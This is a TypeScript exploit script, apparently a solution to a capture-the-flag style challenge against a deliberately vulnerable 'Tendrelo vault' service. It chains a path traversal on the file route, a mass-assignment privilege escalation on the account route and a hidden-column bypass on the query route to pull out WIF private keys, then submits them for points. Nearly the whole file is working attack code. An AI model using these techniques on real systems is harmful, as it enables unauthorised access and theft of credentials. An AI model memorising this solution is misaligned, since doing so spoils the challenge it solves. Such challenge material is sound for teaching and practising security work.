// An exploit kit for the Tendrelo vault (tiers 1 to 3, 6 points).
//
// The vault's source is public in the dev kit, and each tier of this warm-up sits behind one planted weakness:
//
//   tier 1  GET /v1/files only checks that `name` starts with "public/", then normalizes "/srv/vault/" + name, so
//           "public/../keys/tier-01.wif" walks out of public/ and lands on the tier 1 WIF.
//   tier 2  POST /v1/account copies every non-reserved key of its body into the account, and its only required field is
//           display_name, so one body can also carry "clearance": "custodian"; GET /v1/custody/sealed then hands the
//           tier 2 WIF to a custodian.
//   tier 3  POST /v1/query checks only the first column of its SELECT list unless its `strictShow` flag is set, so a
//           "show name, _sealed" list passes on "name" and answers the hidden column holding the tier 3 WIF.
//
// The requests go one at a time in a fixed order over one keep-alive socket, and nothing in them depends on the clock
// or on randomness, so a replay sends the same bytes and leaves the same state: 6 requests, the fewest the routes allow.
import { connect } from 'node:net';

const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error('MAKEFUN_ENV_URL is not set');
const origin = new URL(base);
const host = origin.hostname;
const port = Number(origin.port || 80);

type Answer = { status: number; body: string };

/** One HTTP/1.1 exchange on a fresh keep-alive socket: the exact target and body, a Content-Length, and no more. */
function exchange(method: string, target: string, body: string): Promise<Answer> {
  return new Promise((resolve, reject) => {
    const socket = connect({ host, port });
    const text =
      `${method} ${target} HTTP/1.1\r\nHost: ${host}\r\nContent-Length: ${Buffer.byteLength(body)}\r\n\r\n${body}`;
    let buffer = Buffer.alloc(0);
    const fail = (err: Error) => {
      socket.destroy();
      reject(err);
    };
    socket.on('error', fail);
    socket.on('connect', () => socket.write(text));
    socket.on('data', (chunk) => {
      buffer = Buffer.concat([buffer, chunk]);
      const split = buffer.indexOf('\r\n\r\n');
      if (split < 0) return;
      const header = buffer.subarray(0, split).toString('latin1');
      const length = /^content-length:\s*(\d+)/im.exec(header);
      if (!length) return fail(new Error(`no content-length from ${target}`));
      const want = Number(length[1]);
      const rest = buffer.subarray(split + 4);
      if (rest.length < want) return;
      socket.destroy();
      resolve({ status: Number(header.slice(9, 12)), body: rest.subarray(0, want).toString('utf8') });
    });
  });
}

/** A JSON answer, or null when the vault refused the request. */
async function ask(method: string, target: string, body: string): Promise<any | null> {
  const answer = await exchange(method, target, body);
  if (answer.status !== 200) return null;
  try {
    return JSON.parse(answer.body);
  } catch {
    return null;
  }
}

/** A key as the WIF the vault hands out, trimmed, or '' when the answer held none. */
function wifOf(value: unknown): string {
  const text = typeof value === 'string' ? value.trim() : '';
  return /^[1-9A-HJ-NP-Za-km-z]{51,52}$/.test(text) ? text : '';
}

const keys: Array<[number, string]> = [];

// Tier 1: the file route's path traversal.
const file = await ask('GET', '/v1/files?name=public/../keys/tier-01.wif', '');
const tier1 = wifOf(file?.text);
if (tier1) keys.push([1, tier1]);

// Tier 2: the account route's mass assignment grants custodian clearance; the custody route then releases the key.
const account = await ask('POST', '/v1/account', '{"display_name":"a","clearance":"custodian"}');
if (account?.account?.clearance === 'custodian') {
  const sealed = await ask('GET', '/v1/custody/sealed', '');
  const tier2 = wifOf(sealed?.sealed?.wif);
  if (tier2) keys.push([2, tier2]);
}

// Tier 3: the query route answers the hidden column its non-strict column check lets through.
const query = await ask('POST', '/v1/query', '{"q":"find accounts where plan=\\"custody\\" show name,_sealed"}');
const tier3 = wifOf(query?.rows?.[0]?._sealed);
if (tier3) keys.push([3, tier3]);

// Claim each key once, in tier order.
const claimed: Array<{ tier: number; correct: boolean }> = [];
for (const [tier, key] of keys) {
  const answer = await ask('POST', '/v1/claim', `{"tier":${tier},"key":"${key}"}`);
  if (answer !== null) claimed.push({ tier, correct: answer.correct === true });
}
console.log(JSON.stringify({ claimed }));
